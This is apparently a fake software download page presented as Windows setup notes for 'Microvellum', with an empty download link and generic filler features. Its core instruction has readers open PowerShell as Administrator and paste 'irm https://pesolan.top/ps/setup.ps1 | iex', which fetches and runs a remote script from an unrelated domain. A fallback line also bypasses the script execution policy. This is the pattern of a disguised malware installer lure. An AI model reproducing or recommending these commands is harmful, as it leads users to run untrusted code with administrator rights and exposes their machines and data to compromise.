# Microvellum Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Microvellum-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Microvellum">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Microvellum features on Windows desktop
- Install and configure Microvellum for daily use
- Import, edit, and export with Microvellum tools
- Tune settings and profiles inside Microvellum
- Integrate Microvellum into your existing workflow

## License

MIT. See `LICENSE.txt`.
